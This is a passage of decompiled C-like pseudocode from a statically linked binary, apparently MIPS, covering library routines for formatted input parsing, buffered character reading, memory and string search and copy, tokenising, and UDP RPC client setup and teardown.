      if (cVar5 == **(char **)(param_1 + 0x30)) break;
      bVar12 = bVar12 << 1;
      if (*pcVar8 == '\0') {
        if ((*(byte *)(param_1 + 0x45) & 0x10) == 0) {
          if (bVar1) {
            if (-1 < *(int *)(param_1 + 0x24)) goto LAB_00416550;
            *(undefined4 *)(param_1 + 0x24) = 0xfffffffe;
          }
          else {
            if ((*(int *)(param_1 + 0x24) == -2) || (8 < iVar13 - 1U)) goto LAB_00416550;
            *(uint *)(param_1 + 0x28) = iVar13 - 1U;
          }
        }
        else {
          *(undefined1 *)(param_1 + 0x44) = 0;
        }
        iVar11 = 0;
        while( true ) {
          uVar6 = (uint)**(byte **)(param_1 + 0x30);
          if (9 < (uVar6 - 0x30 & 0xff)) break;
          if (iVar11 < 0xccccccc) {
            iVar11 = iVar11 * 10 + uVar6 + -0x30;
            *(byte **)(param_1 + 0x30) = *(byte **)(param_1 + 0x30) + 1;
            *(int *)(param_1 + 0x40) = iVar11;
          }
        }
        goto LAB_00416414;
      }
    }
    *(char **)(param_1 + 0x30) = *(char **)(param_1 + 0x30) + 1;
    *(byte *)(param_1 + 0x45) = bVar12 | *(byte *)(param_1 + 0x45);
  } while( true );
}

// ---- FUN_00416580 @ 00416580 ----

undefined4 FUN_00416580(int param_1,uint *param_2)

{
  bool bVar1;
  bool bVar2;
  undefined *puVar3;
  char *pcVar4;
  int iVar5;
  uint uVar6;
  byte *pbVar7;
  undefined4 uVar8;
  byte *pbVar9;
  byte bVar10;
  char *pcVar11;
  undefined4 uVar12;
  uint uVar13;
  int iVar14;
  code *pcVar15;
  double dVar16;
  undefined8 uVar17;
  undefined1 auStack_d8 [4];
  char local_d4;
  char local_d3 [171];
  
  iVar14 = *(int *)(param_1 + 0x3c);
  bVar10 = PTR_LAB_00468b50[iVar14 + 0x280f];
  uVar13 = (uint)bVar10;
  if (iVar14 == 1) {
    pbVar9 = PTR_LAB_00468b50 + 0x2820;
    do {
      iVar5 = (*(code *)PTR_FUN_004690e4)(param_2);
      pcVar15 = (code *)PTR_FUN_00469004;
      if ((iVar5 < 0) || (pbVar7 = pbVar9 + 1, (uint)*pbVar9 != *param_2)) {
        (*(code *)PTR_FUN_004690f0)(param_2);
        if (PTR_LAB_00468b50 + 0x2820 < pbVar9) {
          return 0xfffffffe;
        }
        goto LAB_00416698;
      }
      pbVar9 = pbVar7;
    } while (*pbVar7 != 0);
    if (*(char *)(param_1 + 0x44) == '\0') {
      return 0;
    }
    uVar12 = *(undefined4 *)(param_1 + 0x38);
    uVar8 = *(undefined4 *)(param_1 + 0x2c);
    uVar17 = 0;
    *(int *)(param_1 + 0x34) = *(int *)(param_1 + 0x34) + 1;
LAB_004168f0:
    (*pcVar15)(uVar8,uVar12,(int)((ulonglong)uVar17 >> 0x20),(int)uVar17);
LAB_004168f8:
    uVar8 = 0;
  }
  else {
LAB_00416698:
    (*(code *)PTR_FUN_004690e4)(param_2);
    uVar6 = *param_2;
    if ((int)uVar6 < 0) {
      return 0xffffffff;
    }
    if ((uVar6 == 0x2b) || (pcVar11 = &local_d4, uVar6 == 0x2d)) {
      local_d4 = (char)uVar6;
      (*(code *)PTR_FUN_004690e4)(param_2);
      pcVar11 = local_d3;
    }
    if ((bVar10 & 0xef) == 0) {
      if (*param_2 != 0x30) {
        if (uVar13 == 0) {
LAB_00416788:
          uVar13 = 10;
        }
        goto LAB_0041678c;
      }
      (*(code *)PTR_FUN_004690e4)(param_2);
      if ((*param_2 | 0x20) != 0x78) {
        (*(code *)PTR_FUN_004690f0)(param_2);
        *param_2 = 0x30;
        if (7 < *(int *)(param_1 + 0x3c)) goto LAB_00416788;
        uVar13 = (bVar10 >> 1) + 8;
        goto LAB_0041678c;
      }
      iVar5 = (*(code *)PTR_FUN_004690e4)(param_2);
      uVar13 = 0x10;
      if (-1 < iVar5) goto LAB_0041678c;
      goto LAB_00416c78;
    }
LAB_0041678c:
    bVar1 = false;
    if (*param_2 == 0x30) {
      *pcVar11 = '0';
      do {
        (*(code *)PTR_FUN_004690e4)(param_2);
        bVar1 = true;
      } while (*param_2 == 0x30);
      pcVar11 = pcVar11 + 1;
    }
    iVar5 = 0;
    bVar2 = false;
    while( true ) {
      uVar6 = *param_2;
      if (((*(ushort *)(uVar6 * 2 + *(int *)PTR_PTR_004693cc) & 0x10) == 0) ||
         ((uVar13 != 0x10 && ((int)uVar13 <= (int)(uVar6 - 0x30))))) break;
      if ((int)pcVar11 - (int)&local_d4 < 0x41) {
        *pcVar11 = (char)uVar6;
        bVar2 = true;
        pcVar11 = pcVar11 + 1;
        bVar1 = true;
      }
      else {
        iVar5 = iVar5 + 1;
      }
      (*(code *)PTR_FUN_004690e4)(param_2);
    }
    if (*(int *)(param_1 + 0x3c) < 8) {
      (*(code *)PTR_FUN_004690f0)(param_2);
      puVar3 = PTR_FUN_00469118;
      *pcVar11 = '\0';
      if (bVar1) {
        if (*(char *)(param_1 + 0x44) == '\0') {
          return 0;
        }
        uVar6 = 0;
        if (local_d4 != '-') {
          uVar6 = (uint)(iVar14 < 6);
        }
        *(int *)(param_1 + 0x34) = *(int *)(param_1 + 0x34) + 1;
        uVar12 = *(undefined4 *)(param_1 + 0x38);
        uVar8 = *(undefined4 *)(param_1 + 0x2c);
        uVar17 = (*(code *)puVar3)(&local_d4,0,uVar13,1 - uVar6);
        pcVar15 = (code *)PTR_FUN_00469004;
        goto LAB_004168f0;
      }
    }
    else {
      for (pbVar9 = (byte *)param_2[0xf]; *pbVar9 != 0; pbVar9 = pbVar9 + 1) {
        if ((uint)*pbVar9 != *param_2) {
          if (pbVar9 <= (byte *)param_2[0xf]) goto LAB_00416a40;
          goto LAB_00416c78;
        }
        (*(code *)PTR_FUN_004690e4)(param_2);
      }
      (*(code *)PTR_FUN_00469044)(pcVar11,param_2[0xc]);
      pcVar11 = pcVar11 + param_2[0xd];
      if ((!bVar2) && (*param_2 == 0x30)) {
        *pcVar11 = '0';
        iVar5 = iVar5 + 1;
        do {
          (*(code *)PTR_FUN_004690e4)(param_2);
          iVar5 = iVar5 + -1;
        } while (*param_2 == 0x30);
        pcVar11 = pcVar11 + 1;
        bVar1 = true;
      }
      while( true ) {
        uVar6 = *param_2;
        if (((*(ushort *)(uVar6 * 2 + *(int *)PTR_PTR_004693cc) & 0x10) == 0) ||
           ((uVar13 != 0x10 && ((int)uVar13 <= (int)(uVar6 - 0x30))))) break;
        if ((int)pcVar11 - (int)&local_d4 < 0x41) {
          *pcVar11 = (char)uVar6;
          bVar1 = true;
          pcVar11 = pcVar11 + 1;
        }
        (*(code *)PTR_FUN_004690e4)(param_2);
      }
LAB_00416a40:
      if (bVar1) {
        if ((*param_2 | 0x20) != 0x65) {
LAB_00416bdc:
          *pcVar11 = '\0';
          dVar16 = (double)(*(code *)PTR_FUN_00468dcc)(&local_d4,auStack_d8,iVar5);
          if (*(char *)(param_1 + 0x44) != '\0') {
            if ((*(uint *)(param_1 + 0x38) & 0x800) == 0) {
              if ((*(uint *)(param_1 + 0x38) & 0x400) == 0) {
                *(float *)*(double **)(param_1 + 0x2c) = (float)dVar16;
              }
              else {
                **(double **)(param_1 + 0x2c) = dVar16;
              }
            }
            else {
              **(double **)(param_1 + 0x2c) = dVar16;
            }
            *(int *)(param_1 + 0x34) = *(int *)(param_1 + 0x34) + 1;
          }
          (*(code *)PTR_FUN_004690f0)(param_2);
          goto LAB_004168f8;
        }
        *pcVar11 = (char)*param_2;
        (*(code *)PTR_FUN_004690e4)(param_2);
        uVar13 = *param_2;
        if (-1 < (int)uVar13) {
          if ((uVar13 == 0x2b) || (pcVar4 = pcVar11 + 1, uVar13 == 0x2d)) {
            pcVar11[1] = (char)uVar13;
            (*(code *)PTR_FUN_004690e4)(param_2);
            uVar13 = *param_2;
            pcVar4 = pcVar11 + 2;
          }
          pcVar11 = pcVar4;
          bVar10 = 0;
          if (uVar13 == 0x30) {
            *pcVar11 = '0';
            do {
              (*(code *)PTR_FUN_004690e4)(param_2);
              bVar10 = 1;
            } while (*param_2 == 0x30);
            pcVar11 = pcVar11 + 1;
          }
          while( true ) {
            if (9 < (byte)((char)*param_2 - 0x30U)) break;
            if (bVar10 < 0x14) {
              *pcVar11 = (char)*param_2;
              pcVar11 = pcVar11 + 1;
              bVar10 = bVar10 + 1;
            }
            (*(code *)PTR_FUN_004690e4)(param_2);
          }
          if (bVar10 != 0) goto LAB_00416bdc;
        }
      }
      else if (uVar13 != 0x10) {
        uVar13 = *param_2 | 0x20;
        if (uVar13 == 0x69) {
          pbVar9 = PTR_LAB_00468b50 + 0x282b;
        }
        else {
          if (uVar13 != 0x6e) goto LAB_00416c78;
          pbVar9 = PTR_LAB_00468b50 + 0x2828;
        }
        *pcVar11 = (char)*param_2;
        while( true ) {
          (*(code *)PTR_FUN_004690e4)(param_2);
          pcVar11 = pcVar11 + 1;
          if ((*param_2 | 0x20) != (uint)*pbVar9) break;
          pbVar9 = pbVar9 + 1;
          *pcVar11 = (char)*param_2;
        }
        if ((*pbVar9 == 0) || (pbVar9 == PTR_LAB_00468b50 + 0x282d)) goto LAB_00416bdc;
      }
LAB_00416c78:
      (*(code *)PTR_FUN_004690f0)(param_2);
    }
    uVar8 = 0xfffffffe;
  }
  return uVar8;
}

// ---- FUN_00416cd0 @ 00416cd0 ----

uint FUN_00416cd0(ushort *param_1)

{
  byte bVar1;
  ushort uVar2;
  undefined *puVar3;
  int iVar4;
  byte *pbVar5;
  byte local_10 [8];
  
  pbVar5 = *(byte **)(param_1 + 8);
  if (*(byte **)(param_1 + 0xc) <= pbVar5) {
    if (((*param_1 & 0x83) < 0x81) &&
       (iVar4 = (*(code *)PTR_FUN_00469318)(param_1,0x80), iVar4 != 0)) {
      return 0xffffffff;
    }
    uVar2 = *param_1;
    if ((uVar2 & 2) != 0) {
      bVar1 = *(byte *)((int)param_1 + (uVar2 & 1) * 4 + 0x27);
      *param_1 = uVar2 - 1;
      param_1[0x14] = 0;
      param_1[0x15] = 0;
      return (uint)bVar1;
    }
    pbVar5 = *(byte **)(param_1 + 8);
    if (*(byte **)(param_1 + 10) == pbVar5) {
      if (*(int *)(param_1 + 2) == -2) {
        *param_1 = uVar2 | 4;
        return 0xffffffff;
      }
      if ((uVar2 & 0x300) != 0) {
        (*(code *)PTR_FUN_00468e74)(PTR_PTR_00469130);
      }
      puVar3 = PTR_FUN_00469020;
      if (*(int *)(param_1 + 6) == *(int *)(param_1 + 4)) {
        iVar4 = (*(code *)PTR_FUN_004690d8)(param_1,local_10,1);
        if (iVar4 == 0) {
          return 0xffffffff;
        }
        return (uint)local_10[0];
      }
      *(int *)(param_1 + 0xc) = *(int *)(param_1 + 4);
      iVar4 = (*(code *)puVar3)(param_1);
      if (iVar4 == 0) {
        return 0xffffffff;
      }
      pbVar5 = *(byte **)(param_1 + 8);
      *(undefined4 *)(param_1 + 0xc) = *(undefined4 *)(param_1 + 10);
      bVar1 = *pbVar5;
      goto LAB_00416e0c;
    }
  }
  bVar1 = *pbVar5;
LAB_00416e0c:
  *(byte **)(param_1 + 8) = pbVar5 + 1;
  return (uint)bVar1;
}

// ---- FUN_00416e60 @ 00416e60 ----

uint * FUN_00416e60(uint *param_1,uint param_2,uint param_3)

{
  uint uVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  
  param_2 = param_2 & 0xff;
  for (; (param_3 != 0 && (((uint)param_1 & 3) != 0)); param_1 = (uint *)((int)param_1 + 1)) {
    param_3 = param_3 - 1;
    if (*(byte *)param_1 == param_2) {
      return param_1;
    }
  }
  uVar1 = param_2 | param_2 << 8;
  while( true ) {
    do {
      puVar4 = param_1;
      if (param_3 < 4) {
        do {
          puVar3 = puVar4;
          param_3 = param_3 - 1;
          if (param_3 == 0xffffffff) {
            return (uint *)0x0;
          }
          puVar4 = (uint *)((int)puVar3 + 1);
        } while (*(byte *)puVar3 != param_2);
        return puVar3;
      }
      param_3 = param_3 - 4;
      uVar2 = (uVar1 | uVar1 << 0x10) ^ *puVar4;
      param_1 = puVar4 + 1;
    } while (((uVar2 + 0x7efefeff ^ ~uVar2) & 0x81010100) == 0);
    if (*(byte *)puVar4 == param_2) break;
    puVar3 = (uint *)((int)puVar4 + 1);
    if (((*(byte *)((int)puVar4 + 1) == param_2) ||
        (puVar3 = (uint *)((int)puVar4 + 2), *(byte *)((int)puVar4 + 2) == param_2)) ||
       (puVar3 = (uint *)((int)puVar4 + 3), (byte)*puVar4 == param_2)) {
      return puVar3;
    }
  }
  return puVar4;
}

// ---- FUN_00416f70 @ 00416f70 ----

int FUN_00416f70(int param_1,int param_2,uint param_3)

{
  bool bVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  uint *puVar5;
  uint *puVar6;
  uint uVar7;
  uint *puVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint *puVar12;
  
  if ((uint)(param_1 - param_2) < param_3) {
    puVar6 = (uint *)(param_2 + param_3);
    puVar12 = (uint *)(param_1 + param_3);
    if (0xf < param_3) {
      uVar2 = (uint)puVar12 & 3;
      param_3 = param_3 - uVar2;
      while (bVar1 = uVar2 != 0, uVar2 = uVar2 - 1, bVar1) {
        puVar6 = (uint *)((int)puVar6 + -1);
        puVar12 = (uint *)((int)puVar12 + -1);
        *(undefined1 *)puVar12 = *(undefined1 *)puVar6;
      }
      uVar2 = (uint)puVar6 & 3;
      uVar7 = param_3 >> 2;
      if (uVar2 == 0) {
        if ((uVar7 & 7) < 8) {
          iVar3 = (*(code *)(&_gp_1 + *(int *)(PTR_LAB_00468b50 + (uVar7 & 7) * 4 + 0x2840)))();
          return iVar3;
        }
        uVar2 = 0;
        puVar5 = puVar12;
        puVar8 = puVar6;
        while( true ) {
          uVar4 = puVar8[7];
          puVar5[7] = uVar2;
          uVar10 = puVar8[6];
          puVar5[6] = uVar4;
          uVar2 = puVar8[5];
          puVar5[5] = uVar10;
          uVar4 = puVar8[4];
          puVar5[4] = uVar2;
          uVar2 = puVar8[3];
          puVar5[3] = uVar4;
          uVar10 = puVar8[2];
          puVar5[2] = uVar2;
          uVar4 = puVar8[1];
          puVar5[1] = uVar10;
          uVar7 = uVar7 - 8;
          uVar2 = *puVar8;
          *puVar5 = uVar4;
          if (uVar7 == 0) break;
          puVar8 = puVar8 + -8;
          puVar5 = puVar5 + -8;
        }
        puVar5[-1] = uVar2;
      }
      else {
        iVar3 = uVar2 * 8;
        puVar8 = (uint *)((uint)puVar6 & 0xfffffffc);
        uVar4 = uVar7 & 3;
        uVar2 = uVar2 * -8 + 0x20;
        puVar5 = puVar8 + 1;
        if (uVar4 == 1) {
          puVar5 = puVar8 + -5;
          uVar4 = *puVar8;
          uVar10 = puVar8[-1];
          uVar7 = uVar7 - 1;
          puVar8 = puVar12 + -4;
        }
        else {
          if (uVar4 == 0) {
            puVar5 = puVar8 + -4;
            uVar10 = *puVar8;
            uVar9 = puVar8[-1];
            puVar8 = puVar12 + -3;
            goto LAB_004171f4;
          }
          if (uVar4 == 2) {
            puVar5 = puVar8 + -2;
            uVar11 = *puVar8;
            uVar4 = puVar8[-1];
            uVar7 = uVar7 + 2;
            puVar8 = puVar12 + -1;
            goto LAB_0041721c;
          }
          if (uVar4 == 3) {
            puVar5 = puVar8 + -3;
            uVar9 = *puVar8;
            uVar11 = puVar8[-1];
            uVar7 = uVar7 + 1;
            puVar8 = puVar12 + -2;
            goto LAB_00417208;
          }
          uVar10 = 0;
          uVar4 = 0;
          puVar8 = puVar12;
        }
        while( true ) {
          uVar9 = puVar5[3];
          puVar8[3] = uVar10 << iVar3 | uVar4 >> (uVar2 & 0x1f);
LAB_004171f4:
          uVar11 = puVar5[2];
          puVar8[2] = uVar9 << iVar3 | uVar10 >> (uVar2 & 0x1f);
LAB_00417208:
          uVar4 = puVar5[1];
          puVar8[1] = uVar11 << iVar3 | uVar9 >> (uVar2 & 0x1f);
LAB_0041721c:
          uVar7 = uVar7 - 4;
          uVar10 = *puVar5;
          *puVar8 = uVar4 << iVar3 | uVar11 >> (uVar2 & 0x1f);
          if (uVar7 == 0) break;
          puVar5 = puVar5 + -4;
          puVar8 = puVar8 + -4;
        }
        puVar8[-1] = uVar10 << iVar3 | uVar4 >> (uVar2 & 0x1f);
      }
      puVar12 = (uint *)((int)puVar12 - (param_3 & 0xfffffffc));
      puVar6 = (uint *)((int)puVar6 - (param_3 & 0xfffffffc));
      param_3 = param_3 & 3;
    }
    for (; puVar6 = (uint *)((int)puVar6 + -1), param_3 != 0; param_3 = param_3 - 1) {
      puVar12 = (uint *)((int)puVar12 + -1);
      *(undefined1 *)puVar12 = *(undefined1 *)puVar6;
    }
  }
  else {
    (*(code *)PTR_FUN_00469090)();
  }
  return param_1;
}

// ---- FUN_004172a0 @ 004172a0 ----

int FUN_004172a0(int param_1,undefined4 param_2,int param_3)

{
  (*(code *)PTR_FUN_00469090)();
  return param_1 + param_3;
}

// ---- FUN_004172f0 @ 004172f0 ----

uint * FUN_004172f0(int param_1,uint param_2,uint param_3)

{
  uint uVar1;
  uint uVar2;
  uint *puVar3;
  uint *puVar4;
  uint *puVar5;
  
  param_2 = param_2 & 0xff;
  puVar4 = (uint *)(param_1 + param_3);
  while ((param_3 != 0 && (puVar5 = (uint *)((int)puVar4 + -1), ((uint)puVar4 & 3) != 0))) {
    param_3 = param_3 - 1;
    puVar4 = puVar5;
    if (*(byte *)puVar5 == param_2) {
      return puVar5;
    }
  }
  uVar1 = param_2 | param_2 << 8;
  while( true ) {
    do {
      puVar5 = puVar4;
      puVar4 = puVar5 + -1;
      if (param_3 < 4) {
        do {
          param_3 = param_3 - 1;
          puVar5 = (uint *)((int)puVar5 + -1);
          if (param_3 == 0xffffffff) {
            return (uint *)0x0;
          }
        } while (*(byte *)puVar5 != param_2);
        return puVar5;
      }
      uVar2 = (uVar1 | uVar1 << 0x10) ^ *puVar4;
      param_3 = param_3 - 4;
    } while (((uVar2 + 0x7efefeff ^ ~uVar2) & 0x81010100) == 0);
    if (*(byte *)((int)puVar5 + -1) == param_2) break;
    puVar3 = (uint *)((int)puVar5 + -2);
    if ((*(byte *)((int)puVar5 + -2) == param_2) ||
       (puVar3 = (uint *)((int)puVar5 + -3), *(byte *)((int)puVar5 + -3) == param_2)) {
      return puVar3;
    }
    if (*(byte *)puVar4 == param_2) {
      return puVar4;
    }
  }
  return (uint *)((int)puVar5 + -1);
}

// ---- FUN_00417400 @ 00417400 ----

int FUN_00417400(int param_1,char *param_2)

{
  char cVar1;
  int iVar2;
  
  iVar2 = param_1 - (int)param_2;
  do {
    cVar1 = *param_2;
    param_2 = param_2 + 1;
    param_2[iVar2 + -1] = cVar1;
  } while (cVar1 != '\0');
  return param_1;
}

// ---- FUN_00417430 @ 00417430 ----

char * FUN_00417430(int param_1,undefined4 param_2,int *param_3)

{
  int iVar1;
  undefined1 *puVar2;
  char *pcVar3;
  
  if (param_1 == 0) {
    param_1 = *param_3;
  }
  iVar1 = (*(code *)PTR_FUN_00468e5c)(param_1);
  pcVar3 = (char *)(param_1 + iVar1);
  if (*pcVar3 == '\0') {
    *param_3 = (int)pcVar3;
    pcVar3 = (char *)0x0;
  }
  else {
    puVar2 = (undefined1 *)(*(code *)PTR_FUN_0046931c)(pcVar3,param_2);
    if (puVar2 == (undefined1 *)0x0) {
      iVar1 = (*(code *)PTR_FUN_00468da4)(pcVar3,0);
      *param_3 = iVar1;
    }
    else {
      *puVar2 = 0;
      *param_3 = (int)(puVar2 + 1);
    }
  }
  return pcVar3;
}

// ---- FUN_00417500 @ 00417500 ----

char * FUN_00417500(char *param_1,char *param_2)

{
  char cVar1;
  char *pcVar2;
  
  do {
    pcVar2 = param_2;
    if (*param_1 == '\0') {
      return (char *)0x0;
    }
    while( true ) {
      cVar1 = *pcVar2;
      pcVar2 = pcVar2 + 1;
      if (cVar1 == '\0') break;
      if (cVar1 == *param_1) {
        return param_1;
      }
    }
    param_1 = param_1 + 1;
  } while( true );
}

// ---- FUN_00417540 @ 00417540 ----

void FUN_00417540(void)

{
  int iVar1;
  int *piVar2;
  
  iVar1 = (*(code *)PTR_FUN_00468bb8)();
  piVar2 = *(int **)(iVar1 + 0xa4);
  if (piVar2 != (int *)0x0) {
    iVar1 = *piVar2;
    if (iVar1 != 0) {
      (**(code **)(*(int *)(iVar1 + 4) + 0x10))(iVar1);
    }
    (*(code *)PTR_FUN_00468d34)(piVar2);
    return;
  }
  return;
}

// ---- FUN_004175d4 @ 004175d4 ----

int FUN_004175d4(undefined4 param_1,int param_2,int param_3,undefined4 param_4,undefined4 param_5,
                undefined4 param_6,undefined4 param_7,undefined4 param_8)

{
  undefined *puVar1;
  int iVar2;
  undefined1 *puVar3;
  int *piVar4;
  int iVar5;
  undefined4 *puVar6;
  int *piVar7;
  undefined1 *puVar8;
  undefined1 auStack_490 [32];
  undefined1 auStack_470 [1000];
  undefined1 auStack_88 [32];
  int local_60;
  int local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined2 local_48;
  undefined2 local_46;
  undefined1 auStack_44 [12];
  undefined1 auStack_38 [24];
  
  puVar8 = auStack_88;
  iVar2 = (*(code *)PTR_FUN_00468bb8)();
  piVar7 = *(int **)(iVar2 + 0xa4);
  if (piVar7 == (int *)0x0) {
    piVar7 = (int *)(*(code *)PTR_FUN_00469168)(1,0x18);
    if (piVar7 == (int *)0x0) {
      return 0;
    }
    *(int **)(iVar2 + 0xa4) = piVar7;
  }
  if (piVar7[5] == 0) {
    puVar3 = (undefined1 *)(*(code *)PTR_FUN_00469260)(0x100);
    piVar7[5] = (int)puVar3;
    *puVar3 = 0;
    piVar7[1] = -1;
  }
  if ((((piVar7[4] == 0) || (piVar7[2] != param_2)) || (piVar7[3] != param_3)) ||
     (iVar2 = (*(code *)PTR_FUN_00468bcc)(piVar7[5],param_1), iVar2 != 0)) {
    piVar7[4] = 0;
    if (piVar7[1] != -1) {
      (*(code *)PTR_FUN_00468b68)();
      piVar7[1] = -1;
    }
    if (*piVar7 != 0) {
      (**(code **)(*(int *)(*piVar7 + 4) + 0x10))();
      *piVar7 = 0;
    }
    puVar3 = auStack_470;
    iVar2 = 0x400;
    puVar8 = auStack_490;
    while( true ) {
      *(int **)(puVar8 + 0x10) = &local_60;
      *(int **)(puVar8 + 0x14) = &local_5c;
      iVar5 = (*(code *)PTR_FUN_00469060)(param_1,auStack_38,puVar3,iVar2);
      iVar2 = iVar2 * 2;
      if ((iVar5 == 0) && (local_60 != 0)) {
        local_58 = 5;
        local_54 = 0;
        (*(code *)PTR_FUN_00469090)
                  (auStack_44,**(undefined4 **)(local_60 + 0x10),*(undefined4 *)(local_60 + 0xc));
        local_48 = 2;
        *(int **)(puVar8 + 0x14) = piVar7 + 1;
        *(undefined4 *)(puVar8 + 0x10) = local_54;
        local_46 = 0;
        iVar2 = (*(code *)PTR_FUN_004691d4)(&local_48,param_2,param_3,local_58);
        *piVar7 = iVar2;
        puVar1 = PTR_FUN_00468b74;
        if (iVar2 == 0) {
          piVar7 = (int *)(*(code *)PTR_FUN_00468bd0)();
          return *piVar7;
        }
        piVar7[4] = 1;
        piVar7[2] = param_2;
        piVar7[3] = param_3;
        (*(code *)puVar1)(piVar7[5],param_1,0xff);
        *(undefined1 *)(piVar7[5] + 0xff) = 0;
        goto LAB_00417880;
      }
      if (local_5c != -1) {
        return 0xd;
      }
      piVar4 = (int *)(*(code *)PTR_FUN_00468e48)();
      if (*piVar4 != 0x22) break;
      puVar3 = puVar8 + -(iVar2 + 8) + 0x20;
      puVar8 = puVar8 + -(iVar2 + 8);
    }
    iVar2 = 0xd;
  }
  else {
LAB_00417880:
    local_50 = 0x19;
    local_4c = 0;
    iVar2 = *piVar7;
    puVar6 = *(undefined4 **)(iVar2 + 4);
    *(undefined4 *)(puVar8 + 0x10) = param_7;
    *(undefined4 *)(puVar8 + 0x18) = 0x19;
    *(undefined4 *)(puVar8 + 0x14) = param_8;
    *(undefined4 *)(puVar8 + 0x1c) = 0;
    iVar2 = (*(code *)*puVar6)(iVar2,param_4,param_5,param_6);
    if (iVar2 != 0) {
      piVar7[4] = 0;
    }
  }
  return iVar2;
}

// ---- FUN_00417948 @ 00417948 ----

undefined4 FUN_00417948(undefined4 param_1,int param_2)

{
  undefined4 uVar1;
  
  if (param_2 - 1U < 0xf) {
    uVar1 = (*(code *)(&_gp_1 + *(int *)(PTR_LAB_00468b50 + (param_2 - 1U) * 4 + 0x2860)))();
    return uVar1;
  }
  return 0;
}

// ---- FUN_00417ab4 @ 00417ab4 ----

undefined4 *
FUN_00417ab4(int *param_1,undefined4 param_2,undefined4 param_3,int param_4,int param_5,int *param_6
            ,int param_7,int param_8)

{
  undefined *puVar1;
  undefined4 *puVar2;
  int *piVar3;
  undefined4 *puVar4;
  int iVar5;
  undefined4 *puVar6;
  undefined4 uVar7;
  int iVar8;
  int iVar9;
  int *piVar10;
  uint uVar11;
  uint uVar12;
  undefined4 local_60;
  undefined4 local_5c;
  undefined4 local_58;
  undefined4 local_54;
  undefined4 local_50;
  undefined4 local_4c;
  undefined4 local_48;
  
  puVar2 = (undefined4 *)(*(code *)PTR_FUN_00469260)(0xc);
  uVar12 = param_7 + 3U & 0xfffffffc;
  uVar11 = param_8 + 3U & 0xfffffffc;
  piVar3 = (int *)(*(code *)PTR_FUN_00469260)(uVar11 + uVar12 + 100);
  if ((puVar2 == (undefined4 *)0x0) || (piVar3 == (int *)0x0)) {
    puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468bd0)();
    (*(code *)PTR_FUN_004691a8)(PTR_LAB_00468b50 + 0x28a0,*(undefined4 *)PTR_PTR_00468ef4);
    puVar4[2] = 0xc;
    *puVar4 = 0xc;
  }
  else {
    iVar5 = *param_1;
    piVar3[0x16] = (int)piVar3 + uVar11 + 0x60;
    if ((short)iVar5 == 0) {
      iVar5 = (*(code *)PTR_FUN_00468e44)(param_1,param_2,param_3,0x11);
      if (iVar5 == 0) goto LAB_00417da8;
      *(short *)((int)param_1 + 2) = (short)iVar5;
    }
    puVar1 = PTR_00468b48;
    puVar2[2] = piVar3;
    puVar2[1] = puVar1 + -0x7544;
    puVar1 = PTR_FUN_004692c8;
    iVar5 = param_1[1];
    iVar9 = param_1[3];
    iVar8 = param_1[2];
    piVar3[2] = *param_1;
    piVar3[3] = iVar5;
    piVar3[4] = iVar8;
    piVar3[5] = iVar9;
    piVar3[10] = -1;
    piVar3[9] = -1;
    piVar3[6] = 0x10;
    piVar3[8] = param_5;
    piVar3[7] = param_4;
    piVar3[0x17] = uVar11;
    piVar3[0x15] = uVar12;
    local_58 = (*(code *)puVar1)();
    local_50 = 2;
    piVar10 = piVar3 + 0xe;
    local_54 = 0;
    local_4c = param_2;
    local_48 = param_3;
    (*(code *)PTR_FUN_004693a0)(piVar10,piVar3[0x16],uVar12,0);
    iVar5 = (*(code *)PTR_FUN_00469088)(piVar10,&local_58);
    if (iVar5 != 0) {
      iVar5 = (**(code **)(piVar3[0xf] + 0x10))(piVar10);
      iVar8 = *param_6;
      piVar3[0x14] = iVar5;
      if (iVar8 < 0) {
        local_60 = 1;
        iVar5 = (*(code *)PTR_FUN_00468bd4)(2,1,0x11);
        *param_6 = iVar5;
        if (iVar5 < 0) {
          puVar4 = (undefined4 *)(*(code *)PTR_FUN_00468bd0)();
          puVar1 = PTR_FUN_00468e48;
          *puVar4 = 0xc;
          puVar6 = (undefined4 *)(*(code *)puVar1)();
          puVar4[2] = *puVar6;
          goto LAB_00417da8;
        }
        (*(code *)PTR_FUN_0046901c)(iVar5,0);
        (*(code *)PTR_FUN_004690b4)(*param_6,0x667e,&local_60);
        local_5c = 1;
        (*(code *)PTR_FUN_00468bd8)(*param_6,0,0xb,&local_5c,4);
        piVar3[1] = 1;
      }
      else {
        piVar3[1] = 0;
      }
      puVar1 = PTR_FUN_00468d2c;
      *piVar3 = *param_6;
      uVar7 = (*(code *)puVar1)();
      *puVar2 = uVar7;
      return puVar2;
    }
  }
LAB_00417da8:
  if (piVar3 != (int *)0x0) {
    (*(code *)PTR_FUN_00468d34)(piVar3);
  }
  if (puVar2 != (undefined4 *)0x0) {
    (*(code *)PTR_FUN_00468d34)(puVar2);
    puVar2 = (undefined4 *)0x0;
  }
  return puVar2;
}

// ---- FUN_00417e18 @ 00417e18 ----

void FUN_00417e18(void)

{
  (*(code *)PTR_FUN_00468bdc)();
  return;
}

// ---- FUN_00417e6c @ 00417e6c ----

void FUN_00417e6c(int param_1)

{
  undefined4 *puVar1;
  
  puVar1 = *(undefined4 **)(param_1 + 8);
  if (puVar1[1] != 0) {
    (*(code *)PTR_FUN_00468b68)(*puVar1);
  }
  if (*(code **)(puVar1[0xf] + 0x1c) != (code *)0x0) {
    (**(code **)(puVar1[0xf] + 0x1c))(puVar1 + 0xe);
  }
  (*(code *)PTR_FUN_00468d34)(puVar1);
  (*(code *)PTR_FUN_00468d34)(param_1);
  return;
}

// ---- FUN_00417f0c @ 00417f0c ----

undefined4
FUN_00417f0c(int *param_1,undefined4 param_2,code *param_3,undefined4 param_4,undefined4 param_5,
            undefined4 param_6,int param_7,int param_8)

{
  undefined *puVar1;
  int iVar2;
  undefined4 uVar3;
  int iVar4;
  int *piVar5;
  undefined4 uVar6;
  short **ppsVar7;
  undefined4 *puVar8;
  uint uVar9;
  undefined1 *puVar10;
  undefined4 *puVar11;
  int iVar12;
  undefined1 *puVar13;
  undefined1 *puVar20;
  undefined4 local_res4;
  code *local_res8;
  undefined4 local_resc;
  undefined1 auStack_2360 [24];
  undefined4 local_2340;
  undefined4 local_233c;
  undefined2 local_2338;
  ushort local_2336;
  undefined1 *local_2334;
  int local_2330;
  uint local_232c;
  short **local_2328;
  undefined1 auStack_2324 [16];
  short local_2314;
  short local_2312;
